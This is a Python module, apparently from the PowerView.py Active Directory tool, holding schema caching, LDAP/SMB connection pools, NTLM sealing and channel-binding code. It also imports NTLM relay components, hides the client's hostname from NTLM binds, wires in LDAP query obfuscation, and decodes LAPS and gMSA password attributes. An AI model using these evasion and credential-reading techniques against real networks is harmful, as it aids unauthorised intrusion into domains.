#!/usr/bin/env python3
from powerview.utils.session import session_lock, session_locked, share_session_lock
from impacket.spnego import SPNEGO_NegTokenResp
# for relay used
from impacket.examples.ntlmrelayx.servers.httprelayserver import HTTPRelayServer
from impacket.examples.ntlmrelayx.clients.ldaprelayclient import LDAPRelayClient
from impacket.examples.ntlmrelayx.utils.config import NTLMRelayxConfig
from impacket.examples.ntlmrelayx.utils.targetsutils import TargetsProcessor
from impacket.ntlm import NTLMAuthChallenge, NTLMAuthNegotiate, NTLMSSP_NEGOTIATE_SIGN, NTLMSSP_NEGOTIATE_ALWAYS_SIGN, NTLMAuthChallengeResponse, NTLMSSP_NEGOTIATE_KEY_EXCH, NTLMSSP_NEGOTIATE_VERSION, NTLMSSP_NEGOTIATE_UNICODE
from impacket.nt_errors import STATUS_SUCCESS, STATUS_ACCESS_DENIED

from powerview.utils.helpers import (
	get_machine_name,
	host2ip,
	ip2host,
	is_valid_fqdn,
	dn2domain,
	is_ipaddress,
	get_principal_dc_address,
	get_system_nameserver,
	is_proxychains
)
from powerview.lib.resolver import (
	LDAP,
	TRUST,
	EXCHANGE
)
import contextlib
import hashlib
import importlib
import importlib.util
import random
import ssl
import sys
import threading
from collections import OrderedDict
from datetime import datetime, timezone
from hmac import compare_digest
import time
import ldap3
import logging
import json
from struct import unpack
from binascii import unhexlify
import tempfile
import os
import socket
from impacket import ntlm as _impacket_ntlm

from ldap3.operation import bind
from ldap3.core.results import RESULT_SUCCESS, RESULT_STRONGER_AUTH_REQUIRED
from ldap3 import Connection as LDAP3Connection, Server as LDAP3Server
from powerview.lib.ldap3.filters import restore_filter_escape_decoding
from powerview.lib.ldap3.sasl import SaslSocket, install_ldap_protection
from powerview.utils.obfuscation import ObfuscationSettings

restore_filter_escape_decoding()

_LAZY_IMPORTS = {
	'SMBConnection': ('impacket.smbconnection', 'SMBConnection'),
	'SessionError': ('impacket.smbconnection', 'SessionError'),
	'samr': ('impacket.dcerpc.v5.samr', None),
	'epm': ('impacket.dcerpc.v5.epm', None),
	'transport': ('impacket.dcerpc.v5.transport', None),
	'RPC_C_AUTHN_WINNT': ('impacket.dcerpc.v5.rpcrt', 'RPC_C_AUTHN_WINNT'),
	'RPC_C_AUTHN_LEVEL_PKT_PRIVACY': ('impacket.dcerpc.v5.rpcrt', 'RPC_C_AUTHN_LEVEL_PKT_PRIVACY'),
	'RPC_C_AUTHN_GSS_NEGOTIATE': ('impacket.dcerpc.v5.rpcrt', 'RPC_C_AUTHN_GSS_NEGOTIATE'),
	'NULL': ('impacket.dcerpc.v5.dtypes', 'NULL'),
	'uuidtup_to_bin': ('impacket.uuid', 'uuidtup_to_bin'),
	'DCOMConnection': ('impacket.dcerpc.v5.dcomrt', 'DCOMConnection'),
	'wmi': ('impacket.dcerpc.v5.dcom.wmi', None),
	'DCERPCSessionError': ('impacket.dcerpc.v5.dcom.wmi', 'DCERPCSessionError'),
	'load_pfx': ('powerview.utils.certificate', 'load_pfx'),
	'key_to_pem': ('powerview.utils.certificate', 'key_to_pem'),
	'cert_to_pem': ('powerview.utils.certificate', 'cert_to_pem'),
	'adws': ('powerview.lib.adws', None),
	'ADWSConnection': ('powerview.lib.adws.core.connection', 'Connection'),
	'GSSError': ('powerview.lib.krb5.gss', 'GSSError'),
	'accept_ap_rep': ('powerview.lib.krb5.gss', 'accept_ap_rep'),
	'attach_obfuscation': ('powerview.lib.ldapx', 'attach'),
	'detach_obfuscation': ('powerview.lib.ldapx', 'detach'),
}

def _lazy(name):
	ns = globals()
	if name in ns:
		return ns[name]
	mod_name, attr_name = _LAZY_IMPORTS[name]
	mod = importlib.import_module(mod_name)
	val = getattr(mod, attr_name) if attr_name else mod
	ns[name] = val
	return val

def __getattr__(name):
	if name in _LAZY_IMPORTS:
		return _lazy(name)
	raise AttributeError(f"module {__name__!r} has no attribute {name!r}")

def _is_adws_connection(obj):
	mod = sys.modules.get('powerview.lib.adws.core.connection')
	return mod is not None and isinstance(obj, mod.Connection)

def _is_adws_server(obj):
	mod = sys.modules.get('powerview.lib.adws.core.server')
	return mod is not None and isinstance(obj, mod.Server)

_LDAP_FORMATTERS = {
	"sAMAccountType": LDAP.resolve_samaccounttype,
	"lastLogon": LDAP.ldap2datetime,
	"whenCreated": LDAP.resolve_generalized_time,
	"whenChanged": LDAP.resolve_generalized_time,
	"pwdLastSet": LDAP.ldap2datetime,
	"badPasswordTime": LDAP.ldap2datetime,
	"lastLogonTimestamp": LDAP.ldap2datetime,
	"objectGUID": LDAP.bin_to_guid,
	"objectSid": LDAP.bin_to_sid,
	"securityIdentifier": LDAP.bin_to_sid,
	"mS-DS-CreatorSID": LDAP.bin_to_sid,
	"ms-Mcs-AdmPwdExpirationTime": LDAP.ldap2datetime,
	"msLAPS-PasswordExpirationTime": LDAP.ldap2datetime,
	"msDS-ManagedPassword": LDAP.formatGMSApass,
	"msDS-GroupMSAMembership": LDAP.parseMSAMembership,
	"pwdProperties": LDAP.resolve_pwdProperties,
	"userAccountControl": LDAP.resolve_uac,
	"msDS-SupportedEncryptionTypes": LDAP.resolve_enc_type,
	"trustAttributes": TRUST.resolve_trustAttributes,
	"trustType": TRUST.resolve_trustType,
	"trustDirection": TRUST.resolve_trustDirection,
	"msExchVersion": EXCHANGE.resolve_msExchVersion,
	"msDS-AllowedToActOnBehalfOfOtherIdentity": LDAP.resolve_msDSAllowedToActOnBehalfOfOtherIdentity,
	"msDS-TrustForestTrustInfo": LDAP.resolve_msDSTrustForestTrustInfo,
	"pKIExpirationPeriod": LDAP.resolve_pKIExpirationPeriod,
	"pKIOverlapPeriod": LDAP.resolve_pKIOverlapPeriod,
	"msDS-DelegatedMSAState": LDAP.resolve_delegated_msa_state
}

_SCHEMA_CACHE = {}
_SCHEMA_CACHE_LOCK = threading.RLock()
_SCHEMA_DISK_TTL = 7 * 24 * 3600

def _schema_cache_dir():
	return os.path.join(os.path.expanduser("~"), ".powerview", "cache", "schema")

def _schema_cache_path(cache_key):
	digest = hashlib.sha256(f"{cache_key[0]}\x00{cache_key[1]}".encode("utf-8", errors="surrogatepass")).hexdigest()
	return os.path.join(_schema_cache_dir(), f"{digest}.json")

def _first_info_value(info, attr):
	for source in (getattr(info, 'other', None), getattr(info, 'raw', None)):
		if isinstance(source, dict):
			values = source.get(attr)
			if values:
				val = values[0] if isinstance(values, (list, tuple)) else values
				if isinstance(val, bytes):
					val = val.decode('utf-8', errors='replace')
				val = str(val).strip()
				if val:
					return val
	return None

def _schema_cache_key(info):
	if info is None:
		return None
	forest_dn = (
		_first_info_value(info, 'rootDomainNamingContext')
		or _first_info_value(info, 'defaultNamingContext')
		or _first_info_value(info, 'schemaNamingContext')
	)
	schema_entry = getattr(info, 'schema_entry', None)
	if isinstance(schema_entry, (list, tuple)):
		schema_entry = schema_entry[0] if schema_entry else None
	if isinstance(schema_entry, bytes):
		schema_entry = schema_entry.decode('utf-8', errors='replace')
	schema_entry = str(schema_entry).strip() if schema_entry else _first_info_value(info, 'subschemaSubentry')
	if not forest_dn and not schema_entry:
		return None
	return ((forest_dn or '').lower(), (schema_entry or '').lower())

def _format_dsa_info_with_schema(server, schema):
	dsa_info = getattr(server, '_dsa_info', None)
	if dsa_info is None or schema is None:
		return
	from ldap3.protocol.formatters.standard import format_attribute_values
	formatter = getattr(server, 'custom_formatter', None)
	for attribute in getattr(dsa_info, 'other', ()):
		raw_values = dsa_info.raw.get(attribute) if isinstance(getattr(dsa_info, 'raw', None), dict) else None
		if raw_values is not None:
			dsa_info.other[attribute] = format_attribute_values(schema, attribute, raw_values, formatter)

def _get_cached_schema(cache_key, use_disk=True):
	if not cache_key:
		return None
	with _SCHEMA_CACHE_LOCK:
		cached = _SCHEMA_CACHE.get(cache_key)
		if cached is not None:
			return cached
	if not use_disk:
		return None
	path = _schema_cache_path(cache_key)
	try:
		st = os.stat(path)
		if (time.time() - st.st_mtime) > _SCHEMA_DISK_TTL:
			return None
		with open(path, 'r', encoding='utf-8') as f:
			payload = f.read()
		from ldap3.protocol.rfc4512 import SchemaInfo
		from ldap3.protocol.formatters.standard import format_attribute_values
		schema = SchemaInfo.from_json(payload)
		if schema is None or (hasattr(schema, 'is_valid') and not schema.is_valid()):
			return None
		for attribute in getattr(schema, 'other', ()):
			raw_values = schema.raw.get(attribute) if isinstance(getattr(schema, 'raw', None), dict) else None
			if raw_values is not None:
				schema.other[attribute] = format_attribute_values(schema, attribute, raw_values, _LDAP_FORMATTERS)
		with _SCHEMA_CACHE_LOCK:
			_SCHEMA_CACHE[cache_key] = schema
		return schema
	except Exception as e:
		logging.debug(f"[SchemaCache] Ignoring disk schema cache for {cache_key}: {e}")
		return None

def _store_cached_schema(cache_key, schema, use_disk=True):
	if not cache_key or schema is None:
		return
	with _SCHEMA_CACHE_LOCK:
		_SCHEMA_CACHE[cache_key] = schema
	if not use_disk or not hasattr(schema, 'to_json'):
		return
	cache_dir = _schema_cache_dir()
	path = _schema_cache_path(cache_key)
	tmp_path = None
	try:
		os.makedirs(cache_dir, exist_ok=True)
		fd, tmp_path = tempfile.mkstemp(prefix='.schema-', suffix='.tmp', dir=cache_dir)
		with os.fdopen(fd, 'w', encoding='utf-8') as f:
			f.write(schema.to_json())
		os.replace(tmp_path, path)
		tmp_path = None
	except OSError as e:
		logging.debug(f"[SchemaCache] Failed writing disk schema cache {path}: {e}")
	finally:
		if tmp_path is not None:
			try:
				os.unlink(tmp_path)
			except OSError:
				pass

def clear_schema_cache(include_disk=False):
	with _SCHEMA_CACHE_LOCK:
		_SCHEMA_CACHE.clear()
	if include_disk:
		cache_dir = _schema_cache_dir()
		try:
			if os.path.isdir(cache_dir):
				for name in os.listdir(cache_dir):
					if name.endswith('.json'):
						try:
							os.unlink(os.path.join(cache_dir, name))
						except OSError:
							pass
		except OSError:
			pass

_gethostname_lock = threading.Lock()
_original_gethostname = socket.gethostname

def _hide_local_hostname():
	# Process-wide and installed once. The NTLM bind reads the client name here; impacket SMB uses it only for the NetBIOS session name
	with _gethostname_lock:
		if socket.gethostname is _original_gethostname:
			socket.gethostname = lambda: "localhost"

class ConnectionSetupError(Exception):
	"""Raised when a connection cannot be established due to configuration or auth errors."""
	pass

CHANNEL_BINDING_ERROR = '80090346'

def tls_channel_binding_token(peer_certificate):
	from hashlib import md5
	from cryptography import x509
	from cryptography.hazmat.primitives import hashes

	try:
		algorithm = x509.load_der_x509_certificate(peer_certificate).signature_hash_algorithm
	except Exception:
		algorithm = None
	# RFC 5929 section 4.1
	if algorithm is None or isinstance(algorithm, (hashes.MD5, hashes.SHA1)):
		algorithm = hashes.SHA256()
	digest = hashes.Hash(algorithm)
	digest.update(peer_certificate)
	application_data = b'tls-server-end-point:' + digest.finalize()
	bindings = b'\x00' * 16 + len(application_data).to_bytes(4, 'little') + application_data
	return md5(bindings).digest()

WINDOWS_NTLM_VERSION = (10, 0, 26100)
WINDOWS_NTLM_NEGOTIATE_FLAGS = 0xe20882b7
LDAP_SASL_BUFFER_SIZE = 0x400000

class SpnegoNtlmSeal:
	def __init__(self, flags, session_key):
		from Cryptodome.Cipher import ARC4
		self._flags = flags
		self._client_signing_key = _impacket_ntlm.SIGNKEY(flags, session_key)
		self._server_signing_key = _impacket_ntlm.SIGNKEY(flags, session_key, 'Server')
		self._client_handle = ARC4.new(_impacket_ntlm.SEALKEY(flags, session_key)).encrypt
		self._server_handle = ARC4.new(_impacket_ntlm.SEALKEY(flags, session_key, 'Server')).encrypt
		self._sequence = 0
		self._server_sequence = 0

	@staticmethod
	def _signed_seq(seq):
		return seq if seq < 0x80000000 else seq - 0x100000000

	def seal(self, message):
		sealed, signature = _impacket_ntlm.SEAL(
			self._flags, self._client_signing_key, None, message, message,
			self._signed_seq(self._sequence), self._client_handle
		)
		self._sequence = (self._sequence + 1) & 0xFFFFFFFF
		return signature.getData() + sealed

	def unseal(self, message):
		if len(message) < 16:
			raise ldap3.core.exceptions.LDAPSignatureVerificationFailedError(
				f"Truncated sealed LDAP message ({len(message)} bytes)"
			)
		signature = message[:16]
		received_seq = unpack('<I', signature[12:16])[0]
		if received_seq != self._server_sequence:
			raise ldap3.core.exceptions.LDAPSignatureVerificationFailedError(
				f"Out-of-sequence sealed LDAP message (expected {self._server_sequence}, got {received_seq})"
			)
		plain = self._server_handle(message[16:])
		expected = _impacket_ntlm.MAC(
			self._flags, self._server_handle, self._server_signing_key,
			self._signed_seq(self._server_sequence), plain
		).getData()
		if not compare_digest(expected, signature):
			raise ldap3.core.exceptions.LDAPSignatureVerificationFailedError(
				f"Signature verification failed for a sealed LDAP message (expected {expected.hex()}, got {signature.hex()})"
			)
		self._server_sequence = (self._server_sequence + 1) & 0xFFFFFFFF
		return plain

class ConnectionPoolEntry:
	"""Represents a single connection entry in the pool with metadata"""
	
	def __init__(self, connection, domain, created_time=None, *, owns_connection=True):
		self.connection = connection
		self.owns_connection = owns_connection
		self.domain = domain.lower()
		self.created_time = created_time or time.time()
		self.last_used = time.time()
		self.use_count = 0
		self.is_healthy = True
		self._lock = threading.RLock()
	
	def mark_used(self):
		"""Mark this connection as recently used"""
		with self._lock:
			self.last_used = time.time()
			self.use_count += 1

	def mark_failed(self):
		with self._lock:
			self.is_healthy = False
		if not self.owns_connection:
			session_lock(self.connection).interrupted = True
	
	def is_alive(self):
		lock = session_lock(self.connection)
		if not lock.acquire(blocking=False):
			return self.is_healthy
		try:
			if lock.interrupted:
				return self.is_healthy
			if not self.is_healthy:
				return False
			alive = self.connection.is_connection_alive()
			if not alive:
				self.mark_failed()
			return alive
		except Exception:
			self.mark_failed()
			return False
		finally:
			lock.release()

	def close(self):
		with self._lock:
			self.is_healthy = False
		if not self.owns_connection:
			return
		try:
			if hasattr(self.connection, 'close'):
				self.connection.close()
		except Exception as e:
			logging.debug(f"Error closing connection for {self.domain}: {str(e)}")

class ConnectionPool:
	"""
	Advanced connection pool for managing domain connections with:
	- Keep-alive mechanism to maintain connections (disabled by default, enabled when keepalive_interval is set)
	- Connection attempt rate limiting
	- LRU eviction policy
	- Thread-safe operations
	- Background maintenance (disabled by default, enabled when intervals are set)
	"""
	
	_pool_type = 'LDAP'

	def __init__(self, max_connections=10, cleanup_interval=0, keepalive_interval=0):
		if max_connections < 1 or cleanup_interval < 0 or keepalive_interval < 0:
			raise ValueError('Pool size must be positive and maintenance intervals must be nonnegative')
		self.max_connections = max_connections
		self.cleanup_interval = cleanup_interval
		self.keepalive_interval = keepalive_interval
		self._shutdown_in_progress = False

		self._pool = OrderedDict()
		self._pool_lock = threading.RLock()
		self._inflight = {}

		self._connection_attempts = {}
		self._attempts_lock = threading.Lock()
		self._max_connection_attempts = 3
		self._attempt_reset_time = 300
		self._max_attempt_entries = 1024
		
		self._cleanup_thread = None
		self._keepalive_thread = None
		self._shutdown_event = threading.Event()
		self._start_maintenance_threads()
	
	def _start_maintenance_threads(self):
		"""Start the background maintenance threads"""
		if self.cleanup_interval > 0 and (self._cleanup_thread is None or not self._cleanup_thread.is_alive()):
			self._cleanup_thread = threading.Thread(
				target=self._cleanup_worker,
				daemon=True,
				name="ConnectionPool-Cleanup"
			)
			self._cleanup_thread.start()
			logging.debug(f"[ConnectionPool] Started {self._pool_type} connection pool cleanup thread")
		
		if self.keepalive_interval > 0 and (self._keepalive_thread is None or not self._keepalive_thread.is_alive()):
			self._keepalive_thread = threading.Thread(
				target=self._keepalive_worker,
				daemon=True,
				name="ConnectionPool-KeepAlive"
			)
			self._keepalive_thread.start()
			logging.debug(f"[ConnectionPool] Started {self._pool_type} connection pool keep-alive thread")
	
	def _cleanup_worker(self):
		"""Background worker that periodically cleans up expired connections"""
		while not self._shutdown_event.wait(self.cleanup_interval):
			try:
				self._cleanup_expired_connections()
				self._reset_connection_attempts()
			except Exception as e:
				logging.debug(f"[ConnectionPool] Error in {self._pool_type} connection pool cleanup: {str(e)}")
	
	def _keepalive_worker(self):
		"""Background worker that periodically sends keep-alive to maintain connections"""
		while not self._shutdown_event.wait(self.keepalive_interval):
			try:
				self._perform_keepalive()
			except Exception as e:
				logging.debug(f"[ConnectionPool] Error in {self._pool_type} connection pool keep-alive: {str(e)}")
	
	def _perform_keepalive(self):
		"""Send keep-alive to all active connections to maintain them"""
		keepalive_domains = []
		dead_domains = []
		
		with self._pool_lock:
			for domain, entry in list(self._pool.items()):
				keepalive_domains.append((domain, entry))
		
		for domain, entry in keepalive_domains:
			lock = session_lock(entry.connection)
			if not lock.acquire(blocking=False):
				continue
			try:
				if lock.interrupted:
					continue
				if hasattr(entry.connection, 'keep_alive'):
					success = entry.connection.keep_alive()
					if success:
						entry.mark_used()
					else:
						entry.mark_failed()
						dead_domains.append((domain, entry))
						logging.debug(f"[ConnectionPool] {self._pool_type} connection keep-alive failed for domain: {domain}")
				else:
					if entry.is_alive():
						entry.mark_used()
					else:
						dead_domains.append((domain, entry))
						logging.debug(f"[ConnectionPool] {self._pool_type} connection dead during keep-alive for domain: {domain}")
			except Exception as e:
				entry.mark_failed()
				dead_domains.append((domain, entry))
				logging.debug(f"[ConnectionPool] {self._pool_type} keep-alive error for domain {domain}: {str(e)}")
			finally:
				lock.release()

		for domain, entry in dead_domains:
			self.remove_connection(domain, expected=entry)
	
	def _cleanup_expired_connections(self):
		"""Remove only truly dead connections from the pool"""
		self.health_check()
	
	def _prune_connection_attempts_locked(self, current_time):
		"""Prune expired and excess connection attempt entries (caller holds _attempts_lock)."""
		expired = [
			d for d, (_, last_attempt_time) in self._connection_attempts.items()
			if (current_time - last_attempt_time) > self._attempt_reset_time
		]
		for d in expired:
			del self._connection_attempts[d]
			logging.debug(f"[ConnectionPool] {self._pool_type} reset connection attempts for domain: {d}")
		max_entries = getattr(self, '_max_attempt_entries', 1024)
		overflow = len(self._connection_attempts) - max_entries
		if overflow > 0:
			oldest = sorted(self._connection_attempts.items(), key=lambda kv: kv[1][1])
			for d, _ in oldest[:overflow]:
				del self._connection_attempts[d]

	def _reset_connection_attempts(self):
		"""Reset connection attempt counters for domains after timeout"""
		current_time = time.time()
		with self._attempts_lock:
			self._prune_connection_attempts_locked(current_time)

	def _can_attempt_connection(self, domain):
		"""Check if we can attempt a connection to the domain (rate limiting)"""
		current_time = time.time()
		with self._attempts_lock:
			self._prune_connection_attempts_locked(current_time)
			if domain in self._connection_attempts:
				attempts, last_attempt_time = self._connection_attempts[domain]
				if attempts >= self._max_connection_attempts and (current_time - last_attempt_time) < 60:
					return False
		return True

	def _record_connection_attempt(self, domain, success=False):
		"""Record a connection attempt (success or failure)"""
		current_time = time.time()
		with self._attempts_lock:
			if success:
				if domain in self._connection_attempts:
					del self._connection_attempts[domain]
			else:
				attempts, _ = self._connection_attempts.get(domain, (0, 0))
				self._connection_attempts[domain] = (attempts + 1, current_time)
				self._prune_connection_attempts_locked(current_time)
	
	def get_connection(self, domain, connection_factory, *, verify_alive=True):
		domain = domain.lower()
		while True:
			with self._pool_lock:
				entry = self._pool.get(domain)
				if entry and entry.is_healthy:
					entry.mark_used()
					self._pool.move_to_end(domain)
					logging.debug(f"[ConnectionPool] {self._pool_type} Reusing connection for domain: {domain}")
					return entry.connection

				inflight = self._inflight.get(domain)
				if inflight is None:
					if not self._can_attempt_connection(domain):
						raise ConnectionError(f"Too many recent failed connection attempts to domain {domain}")
					inflight = {'event': threading.Event(), 'connection': None, 'error': None}
					self._inflight[domain] = inflight
					leader = True
				else:
					leader = False

			if not leader:
				inflight['event'].wait()
				if inflight['error'] is not None:
					raise inflight['error']
				if inflight['connection'] is not None:
					with self._pool_lock:
						entry = self._pool.get(domain)
						if entry and entry.is_healthy:
							entry.mark_used()
							self._pool.move_to_end(domain)
							return entry.connection
					return inflight['connection']
				continue

			new_connection = None
			discarded = []
			try:
				new_connection = connection_factory()
				if verify_alive and not new_connection.is_connection_alive():
					raise ConnectionError(f"Created connection for {domain} is not alive")
			except BaseException as error:
				if new_connection is not None:
					try:
						if hasattr(new_connection, 'close'):
							new_connection.close()
					except Exception:
						pass
				if isinstance(error, Exception):
					self._record_connection_attempt(domain, success=False)
					logging.warning(f"Failed to create connection for domain {domain}: {error}")
				with self._pool_lock:
					inflight['error'] = error
					if self._inflight.get(domain) is inflight:
						del self._inflight[domain]
				inflight['event'].set()
				raise

			with self._pool_lock:
				existing = self._pool.get(domain)
				if existing and existing.is_healthy:
					existing.mark_used()
					self._pool.move_to_end(domain)
					selected = existing.connection
					logging.debug(f"[ConnectionPool] {self._pool_type} Reusing connection for domain: {domain}")
					if new_connection is not selected:
						discarded.append(ConnectionPoolEntry(new_connection, domain))
				else:
					if existing:
						discarded.append(self._pool.pop(domain))
					if len(self._pool) >= self.max_connections:
						discarded.append(self._pool.popitem(last=False)[1])
						logging.debug(f"[ConnectionPool] {self._pool_type} Evicting connection for domain: {discarded[-1].domain}")
					entry = ConnectionPoolEntry(new_connection, domain)
					entry.mark_used()
					self._pool[domain] = entry
					selected = new_connection
					logging.debug(f"[ConnectionPool] {self._pool_type} Added connection for domain: {domain}")
				inflight['connection'] = selected
				if self._inflight.get(domain) is inflight:
					del self._inflight[domain]
			inflight['event'].set()
			for entry in discarded:
				entry.close()
			self._record_connection_attempt(domain, success=True)
			return selected

	def entries(self) -> list[ConnectionPoolEntry]:
		with self._pool_lock:
			return list(self._pool.values())

	def add_connection(self, connection, domain, *, owns_connection=True, verify_alive=True):
		domain = domain.lower()
		if verify_alive and not connection.is_connection_alive():
			raise ConnectionError(f"Cannot add dead connection for domain {domain}")
		discarded = []
		with self._pool_lock:
			existing = self._pool.get(domain)
			if existing and existing.connection is connection and existing.is_healthy:
				existing.owns_connection = owns_connection
				existing.mark_used()
				self._pool.move_to_end(domain)
				return
			if existing:
				self._pool.pop(domain)
				if existing.connection is not connection:
					discarded.append(existing)
			if len(self._pool) >= self.max_connections:
				discarded.append(self._pool.popitem(last=False)[1])
				logging.debug(f"[ConnectionPool] {self._pool_type} Evicting connection for domain: {discarded[-1].domain}")
			self._pool[domain] = ConnectionPoolEntry(connection, domain, owns_connection=owns_connection)
			logging.debug(f"[ConnectionPool] {self._pool_type} Added connection for domain: {domain}")
		for entry in discarded:
			entry.close()

	def remove_connection(self, domain, expected=None):
		with self._pool_lock:
			if expected is not None and self._pool.get(domain.lower()) is not expected:
				return
			entry = self._pool.pop(domain.lower(), None)
		if entry:
			entry.close()
			logging.debug(f"[ConnectionPool] {self._pool_type} Removed connection for domain: {entry.domain}")

	def get_all_domains(self):
		"""Get list of all domains with active connections"""
		with self._pool_lock:
			return list(self._pool.keys())
	
	def get_pool_stats(self):
		"""Get detailed statistics about the connection pool"""
		with self._pool_lock:
			snapshot = list(self._pool.items())
			with self._attempts_lock:
				failed_attempts = len(self._connection_attempts)
			stats = {
				'total_connections': len(snapshot),
				'max_connections': self.max_connections,
				'failed_attempts': failed_attempts,
				'domains': {}
			}

		# Check liveness outside pool lock
		for domain, entry in snapshot:
			stats['domains'][domain] = {
				'last_used': entry.last_used,
				'use_count': entry.use_count,
				'age': time.time() - entry.created_time,
				'is_alive': entry.is_healthy
			}

		return stats
	
	def health_check(self):
		"""Perform a health check on all connections and remove dead ones"""
		# Snapshot entries under lock, check liveness outside
		candidates = []
		with self._pool_lock:
			for domain, entry in list(self._pool.items()):
				candidates.append((domain, entry))

		dead_domains = []
		for domain, entry in candidates:
			if not entry.is_alive():
				dead_domains.append((domain, entry))

		for domain, entry in dead_domains:
			self.remove_connection(domain, expected=entry)

		return len(dead_domains)
	
	def shutdown(self):
		"""Shutdown the connection pool and cleanup all resources"""
		with self._pool_lock:
			if self._shutdown_in_progress:
				return  # Prevent recursive shutdown
			self._shutdown_in_progress = True
		logging.debug(f"[ConnectionPool] {self._pool_type} shutting down connection pool...")
		
		try:
			self._shutdown_event.set()
			
			# Only join cleanup thread if it was started
			if hasattr(self, '_cleanup_thread') and self._cleanup_thread and self._cleanup_thread is not threading.current_thread() and self._cleanup_thread.is_alive():
				self._cleanup_thread.join(timeout=5)
			
			# Only join keepalive thread if it was started
			if hasattr(self, '_keepalive_thread') and self._keepalive_thread and self._keepalive_thread is not threading.current_thread() and self._keepalive_thread.is_alive():
				self._keepalive_thread.join(timeout=5)
			
			with self._pool_lock:
				entries = list(self._pool.values())
				self._pool.clear()
			for entry in entries:
				entry.close()

			logging.debug(f"[ConnectionPool] {self._pool_type} connection pool shutdown complete")
		except Exception as e:
			logging.debug(f"[ConnectionPool] {self._pool_type} error during connection pool shutdown: {str(e)}")
	
	def __del__(self):
		if hasattr(self, '_shutdown_in_progress') and self._shutdown_in_progress:
			return  # Prevent recursive shutdown
		
		try:
			self.shutdown()
		except Exception:
			pass

class SMBConnectionEntry(ConnectionPoolEntry):
	"""Represents a single SMB connection entry in the pool with metadata"""
	
	def __init__(self, connection, host, created_time=None, auth_key=None):
		super().__init__(connection, host, created_time)
		self.host = host.lower()
		self.auth_key = auth_key
		self.last_check_time = time.time()
		try:
			connection._smb_lock = self._lock
		except Exception:
			pass
	
	def is_alive(self, force_check=False, blocking=False):
		"""Check if the underlying SMB connection is still alive"""
		if not self._lock.acquire(blocking=blocking):
			return self.is_healthy
		try:
			if not self.is_healthy:
				return False
			current_time = time.time()
			if force_check or (current_time - self.last_check_time > 60):
				try:
					self.connection._SMBConnection.echo()
					self.last_check_time = current_time
					return True
				except Exception:
					self.is_healthy = False
					return False
			return True
		finally:
			self._lock.release()
	
	def close(self):
		"""Close the underlying SMB connection"""
		with self._lock:
			self.is_healthy = False
			try:
				if hasattr(self.connection, 'close'):
					self.connection.close()
			except Exception as e:
				logging.debug(f"[SMBConnectionPool] error closing SMB connection for {self.host}: {str(e)}")

class SMBConnectionPool(ConnectionPool):
	"""
	Specialized connection pool for managing SMB connections keyed by
	(host, auth_key) with thread-safe keep-alive and eviction.
	"""
	
	_pool_type = 'SMB'

	def __init__(self, max_connections=20, cleanup_interval=0, keepalive_interval=300):
		super().__init__(max_connections, cleanup_interval, keepalive_interval)

	@staticmethod
	def _normalize_key(host, auth_key=None):
		if isinstance(host, tuple):
			return (str(host[0]).lower(), host[1])
		return (str(host).lower(), auth_key)

	def _perform_keepalive(self):
		"""Send keep-alive to all active SMB connections to maintain them"""
		keepalive_entries = []
		dead_entries = []
		
		with self._pool_lock:
			for key, entry in list(self._pool.items()):
				keepalive_entries.append((key, entry))
		
		for key, entry in keepalive_entries:
			if not entry._lock.acquire(blocking=False):
				continue
			try:
				if entry.is_alive(force_check=True, blocking=True):
					entry.mark_used()
				else:
					dead_entries.append((key, entry))
					logging.debug(f"[SMBConnectionPool] {self._pool_type} SMB connection dead during keep-alive for host: {entry.host}")
			except Exception as e:
				dead_entries.append((key, entry))
				logging.debug(f"[SMBConnectionPool] {self._pool_type} SMB keep-alive error for host {entry.host}: {str(e)}")
			finally:
				entry._lock.release()
		
		for key, entry in dead_entries:
			self.remove_connection(key, expected=entry)
	
	def get_connection(self, host, connection_factory, show_exceptions=True, auth_key=None):
		"""
		Get an SMB connection for the specified host and credential key, creating one if necessary.
		"""
		pool_key = self._normalize_key(host, auth_key)
		host_lower = pool_key[0]

		if not self._can_attempt_connection(pool_key):
			error = ConnectionError(f"Too many recent failed SMB connection attempts to host {host_lower}")
			if show_exceptions:
				raise error
			return None

		# Check for existing live connection (lock held briefly, no I/O)
		stale_entry = None
		with self._pool_lock:
			if pool_key in self._pool:
				entry = self._pool[pool_key]
				if entry.is_healthy:
					entry.mark_used()
					self._pool.move_to_end(pool_key)
					logging.debug(f"[SMBConnectionPool] {self._pool_type} reusing existing SMB connection for host: {host_lower}")
					return entry.connection
				else:
					stale_entry = self._pool.pop(pool_key)
					logging.debug(f"[SMBConnectionPool] {self._pool_type} removed dead SMB connection for host: {host_lower}")
		if stale_entry is not None:
			stale_entry.close()

		# Factory call outside the lock — may block on TCP connect/auth
		try:
			new_connection = connection_factory()
		except Exception as e:
			self._record_connection_attempt(pool_key, success=False)
			if show_exceptions:
				logging.error(f"Failed to create SMB connection for host {host_lower}: {str(e)}")
				raise
			return None

		# Re-acquire lock to insert the new connection
		discarded = []
		selected = new_connection
		with self._pool_lock:
			if pool_key in self._pool:
				existing = self._pool[pool_key]
				if existing.is_healthy:
					existing.mark_used()
					self._pool.move_to_end(pool_key)
					logging.debug(f"[SMBConnectionPool] {self._pool_type} discarding duplicate SMB connection for host: {host_lower}")
					discarded.append(new_connection)
					selected = existing.connection
				else:
					discarded.append(self._pool.pop(pool_key))

			if selected is new_connection:
				if len(self._pool) >= self.max_connections:
					oldest_key, oldest_entry = self._pool.popitem(last=False)
					discarded.append(oldest_entry)
					logging.debug(f"[SMBConnectionPool] {self._pool_type} evicted oldest SMB connection for host: {oldest_entry.host}")

				entry = SMBConnectionEntry(new_connection, host_lower, auth_key=pool_key[1])
				entry.mark_used()
				self._pool[pool_key] = entry
				logging.debug(f"[SMBConnectionPool] {self._pool_type} created new SMB connection for host: {host_lower}")

		for item in discarded:
			try:
				if hasattr(item, 'close'):
					item.close()
			except Exception:
				pass

		if selected is new_connection:
			self._record_connection_attempt(pool_key, success=True)
		return selected

	def remove_connection(self, host, expected=None, auth_key=None):
		"""Remove SMB connection(s) for a host (or exact (host, auth_key)) from the pool."""
		removed = []
		with self._pool_lock:
			if isinstance(host, tuple) or auth_key is not None:
				pool_key = self._normalize_key(host, auth_key)
				if expected is not None and self._pool.get(pool_key) is not expected:
					return
				entry = self._pool.pop(pool_key, None)
				if entry is not None:
					removed.append(entry)
			else:
				host_lower = str(host).lower()
				for key in [k for k in list(self._pool.keys()) if (k[0] if isinstance(k, tuple) else k) == host_lower]:
					if expected is not None and self._pool.get(key) is not expected:
						continue
					entry = self._pool.pop(key, None)
					if entry is not None:
						removed.append(entry)
		for entry in removed:
			entry.close()
